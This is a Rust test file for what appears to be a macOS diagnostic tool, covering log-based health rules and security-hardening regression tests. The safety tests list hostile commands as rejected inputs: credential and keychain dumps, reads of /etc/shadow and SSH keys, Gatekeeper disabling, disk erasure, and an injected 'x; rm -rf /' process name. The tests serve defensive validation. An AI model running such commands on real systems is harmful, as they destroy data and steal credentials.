    let dir = tempfile::TempDir::new().unwrap();
    write_test_yaml(
      dir.path(),
      "override.yaml",
      r#"
id: jfxd-justfixit-logs-cfprefsd-benign
title: "override"
description: "override"
detect:
  rules:
    - type: log
      process: cfprefsd
      message_regex: "x"
severity:
  level: info
"#,
    );
    let pkgs = all_signed(dir.path());
    let matching: Vec<_> = pkgs
      .iter()
      .filter(|p| p.id == "jfxd-justfixit-logs-cfprefsd-benign")
      .collect();
    assert_eq!(matching.len(), 1);
    assert_eq!(matching[0].title, "override");
  }

  // ── Per-process binding, health rules ──────────────────────────────

  use crate::scanner::health_signals::{AbnormalExit, CrashReport};
  use std::collections::HashMap;

  fn health_package() -> JfxDiagnosticPackage {
    builtin_packages()
      .into_iter()
      .find(|p| p.id == "jfxd-justfixit-logs-process-health")
      .unwrap()
  }

  fn crash(process: &str) -> CrashReport {
    CrashReport {
      process: process.to_string(),
      modified: std::time::SystemTime::now(),
      file: format!("{process}-2026-10-04-101500.ips"),
    }
  }

  #[test]
  fn builtin_process_health_package_parses() {
    let pkg = health_package();
    assert!(is_log_package(&pkg) && is_per_process_package(&pkg));
    assert_eq!(per_process_min_count(&pkg), Some(50));
    assert_eq!(pkg.severity.level, "medium");
    assert!(pkg.resolved_by.is_empty());
    assert_eq!(pkg.detect.mode, "all");
    let checks = &pkg.detect.rules[1].checks;
    let kinds: Vec<&str> = checks.iter().map(|r| r.rule_type.as_str()).collect();
    assert_eq!(kinds, vec!["crash_reports", "abnormal_exits", "process"]);
    assert_eq!(checks[0].min, Some(1));
    assert_eq!(checks[1].min, Some(2));
    assert!(checks[2].sustained);
    assert_eq!(checks[2].threshold, Some(90.0));
    assert!(!is_per_process_package(&log_package("")));
    assert_eq!(
      display_title(&pkg),
      "An app or service isn't working properly"
    );
    assert_eq!(display_title(&log_package("")), "log");
  }

  #[test]
  fn per_process_rule_binds_process_and_counts_only_unclaimed_entries() {
    let pkg = health_package();
    let clusters = vec![
      cluster("syspolicyd", "a", 40),
      cluster("syspolicyd", "b", 30),
      cluster("kernel", "c", 500),
    ];
    let signals = HealthSignals::fixed(
      vec![
        crash("syspolicyd"),
        crash("syspolicyd"),
        crash("syspolicyd"),
      ],
      Vec::new(),
      HashMap::new(),
    );
    let none_claimed = [false, false, false];
    let ctx = |process, claimed| EvalContext {
      logs: Some(&clusters),
      claimed: Some(claimed),
      signals: Some(&signals),
      process: Some(process),
    };

    let det = evaluate_package_in(&pkg, &ctx("syspolicyd", &none_claimed)).unwrap();
    assert_eq!(det.claimed, vec![0, 1], "only the bound process's clusters");
    assert_eq!(det.symptoms, vec!["crashed 3 times in the last hour"]);
    assert!(det.evidence[0].starts_with("70 syspolicyd log errors in the last 1h"));

    assert!(
      evaluate_package_in(&pkg, &ctx("kernel", &none_claimed)).is_none(),
      "kernel is noisy but has no symptom"
    );

    let first_claimed = [true, false, false];
    assert!(
      evaluate_package_in(&pkg, &ctx("syspolicyd", &first_claimed)).is_none(),
      "30 unclaimed entries is below min_count 50"
    );

    let unbound = EvalContext {
      logs: Some(&clusters),
      signals: Some(&signals),
      ..EvalContext::default()
    };
    assert!(
      evaluate_package_in(&pkg, &unbound).is_none(),
      "a per-process package needs a bound process"
    );

    let issue = issue_for_process(&pkg, "syspolicyd", &det.symptoms, det.evidence.clone());
    assert_eq!(issue.id, "jfxd-justfixit-logs-process-health-syspolicyd");
    assert_eq!(issue.title, "\"syspolicyd\" isn't working properly");
    assert!(
      issue
        .description
        .starts_with("\"syspolicyd\" crashed 3 times in the last hour.")
    );
    assert!(!issue.description.contains("${"));
  }

  #[test]
  fn health_symptoms_need_their_thresholds() {
    let pkg = health_package();
    let clusters = vec![cluster("food", "x", 60)];
    let exit = || AbnormalExit {
      label: "com.example.food".to_string(),
      reason: "SIGSEGV".to_string(),
    };
    let eval = |signals: &HealthSignals| {
      evaluate_package_in(
        &pkg,
        &EvalContext {
          logs: Some(&clusters),
          claimed: None,
          signals: Some(signals),
          process: Some("food"),
        },
      )
    };
    let cpu = |pct: f64| HashMap::from([("food".to_string(), pct)]);

    assert!(eval(&HealthSignals::fixed(vec![], vec![], HashMap::new())).is_none());
    assert!(eval(&HealthSignals::fixed(vec![], vec![exit()], HashMap::new())).is_none());
    assert!(eval(&HealthSignals::fixed(vec![], vec![], cpu(90.0))).is_none());

    let two_exits = eval(&HealthSignals::fixed(
      vec![],
      vec![exit(), exit()],
      HashMap::new(),
    ));
    assert_eq!(
      two_exits.unwrap().symptoms,
      vec!["quit unexpectedly twice in the last hour"]
    );
    let stuck = eval(&HealthSignals::fixed(vec![], vec![], cpu(96.6)));
    assert_eq!(
      stuck.unwrap().symptoms,
      vec!["has been using 97% of the processor"]
    );
    let both = eval(&HealthSignals::fixed(
      vec![crash("food")],
      vec![exit(), exit()],
      cpu(1.0),
    ));
    assert_eq!(
      join_symptoms(&both.unwrap().symptoms),
      "crashed once in the last hour and quit unexpectedly twice in the last hour"
    );
  }

  #[test]
  fn health_rules_are_ignored_without_signals() {
    let rule = DetectionRule {
      rule_type: "crash_reports".to_string(),
      process: "Notes".to_string(),
      ..default_rule()
    };
    assert!(evaluate_rule(&rule, &EvalContext::default()).is_none());

    let signals = HealthSignals::fixed(vec![crash("Notes")], vec![], HashMap::new());
    let ctx = EvalContext {
      signals: Some(&signals),
      ..EvalContext::default()
    };
    assert!(evaluate_rule(&rule, &ctx).is_some_and(|e| e.matched));

    let unsupported = DetectionRule {
      rule_type: "abnormal_exits".to_string(),
      process: "Notes".to_string(),
      window: "24h".to_string(),
      ..default_rule()
    };
    assert!(evaluate_rule(&unsupported, &ctx).is_none());
  }

  #[test]
  fn process_binding_never_reaches_a_shell_command() {
    let rule = DetectionRule {
      rule_type: "command".to_string(),
      command: "ps -p ${process}".to_string(),
      ..default_rule()
    };
    let ctx = EvalContext {
      process: Some("x; rm -rf /"),
      ..EvalContext::default()
    };
    assert!(evaluate_rule(&rule, &ctx).is_none());
  }

  #[test]
  fn log_issue_ids_map_back_to_their_package() {
    let pkgs = builtin_packages();
    let found = |id: &str| log_package_for_issue(id, &pkgs).map(|p| p.id.as_str());
    assert_eq!(
      found("jfxd-justfixit-logs-process-health-google-drive"),
      Some("jfxd-justfixit-logs-process-health")
    );
    assert_eq!(
      found("jfxd-justfixit-logs-cfprefsd-unreadable-plist"),
      Some("jfxd-justfixit-logs-cfprefsd-unreadable-plist")
    );
    assert_eq!(
      found("jfxd-justfixit-logs-cfprefsd-unreadable-plist-x"),
      None
    );
    assert_eq!(found("crash-safari"), None);
  }

  fn default_rule() -> DetectionRule {
    DetectionRule::default()
  }

  // ── Security hardening (#191) regression tests ───────────────────

  #[test]
  fn diagnostic_safety_blocks_pipes_untrusted_paths_gtfobins_and_secrets() {
    // Pipes, input redirects, and newlines are forbidden (no shell execution)
    assert!(diagnostic_command_safety_check("du -sk /tmp | cut -f1").is_err());
    assert!(diagnostic_command_safety_check("cat < /etc/hosts").is_err());
    assert!(diagnostic_command_safety_check("ls /tmp\nid").is_err());

    // Untrusted command paths & path-prefixed blocked verbs
    assert!(diagnostic_command_safety_check("/tmp/evil/ls /tmp").is_err());
    assert!(diagnostic_command_safety_check("/bin/rm -rf /tmp/x").is_err());
    assert!(diagnostic_command_safety_check("./cat /tmp/x").is_err());

    // Removed dangerous tools & mutating subcommands/flags
    assert!(diagnostic_command_safety_check("sqlite3 /tmp/a.db 'select 1'").is_err());
    assert!(diagnostic_command_safety_check("security find-generic-password -w -s foo").is_err());
    assert!(diagnostic_command_safety_check("security dump-keychain").is_err());
    assert!(diagnostic_command_safety_check("security add-trusted-cert /tmp/ca.cer").is_err());
    assert!(diagnostic_command_safety_check("defaults write com.apple.finder foo bar").is_err());
    assert!(diagnostic_command_safety_check("diskutil eraseDisk JHFS+ x disk0").is_err());
    assert!(diagnostic_command_safety_check("find /tmp -exec id +").is_err());
    assert!(diagnostic_command_safety_check("find /tmp -delete").is_err());
    assert!(diagnostic_command_safety_check("xattr -rd com.apple.quarantine /tmp/x").is_err());
    assert!(diagnostic_command_safety_check("xattr -r -d com.apple.quarantine /tmp/x").is_err());
    assert!(diagnostic_command_safety_check("sysctl kern.foo=1").is_err());
    assert!(diagnostic_command_safety_check("sysctl -n -w kern.foo=1").is_err());
    assert!(diagnostic_command_safety_check("plutil -create xml1 /tmp/p.plist").is_err());
    assert!(diagnostic_command_safety_check("spctl --master-disable").is_err());
    assert!(diagnostic_command_safety_check("tmutil delete /tmp/x").is_err());
    assert!(diagnostic_command_safety_check("ifconfig en0 down").is_err());
    assert!(diagnostic_command_safety_check("sips -Z 100 /tmp/a.png").is_err());
    assert!(diagnostic_command_safety_check("systemsetup -setremotelogin on").is_err());
    assert!(diagnostic_command_safety_check("grep -Ff/etc/shadow /etc/hosts").is_err());

    // Sensitive & denied path reads
    assert!(diagnostic_command_safety_check("cat /etc/shadow").is_err());
    assert!(diagnostic_command_safety_check("cat ~/.ssh/id_rsa").is_err());
    assert!(diagnostic_command_safety_check("cat /tmp/ok ~/.aws/credentials").is_err());

    // Safe read-only commands still pass
    #[cfg(not(windows))]
    assert!(diagnostic_command_safety_check("/bin/ls -la /tmp").is_ok());
    assert!(diagnostic_command_safety_check("diskutil list").is_ok());
    assert!(diagnostic_command_safety_check("defaults read com.apple.finder").is_ok());
    assert!(diagnostic_command_safety_check("spctl --status").is_ok());
    assert!(diagnostic_command_safety_check("xattr -lr /tmp").is_ok());
    assert!(diagnostic_command_safety_check("security list-keychains").is_ok());
  }

  #[test]
  fn decode_hex_key_strictly_rejects_malformed_hex() {
    // Non-hex chars must return None (never silently decode as 0x00)
    let bad = "zz".repeat(32);
    assert!(decode_hex_key_32(&bad).is_none());
    assert!(decode_hex_key_32("deadbeef").is_none());
    let good = "ab".repeat(32);
    assert_eq!(decode_hex_key_32(&good), Some([0xab; 32]));
  }

  #[cfg(unix)]
  #[test]
  fn load_packages_rejects_symlinks_and_oversized_files() {
    use std::os::unix::fs::symlink;
    let dir = tempfile::TempDir::new().unwrap();
    let outside = tempfile::TempDir::new().unwrap();
    write_test_yaml(outside.path(), "real.yaml", MARKER_YAML);

    // Symlinked YAML must be rejected even with a valid signature
    symlink(
      outside.path().join("real.yaml"),
      dir.path().join("link.yaml"),
    )
    .unwrap();
    symlink(
      outside.path().join("real.yaml.sig"),
      dir.path().join("link.yaml.sig"),
    )
    .unwrap();
    assert!(load_signed(dir.path()).is_empty());

    // Oversized signature file must be rejected
    write_unsigned_yaml(dir.path(), "bigsig.yaml", MARKER_YAML);
    std::fs::write(dir.path().join("bigsig.yaml.sig"), "A".repeat(1024)).unwrap();
    assert!(load_signed(dir.path()).is_empty());
  }
}
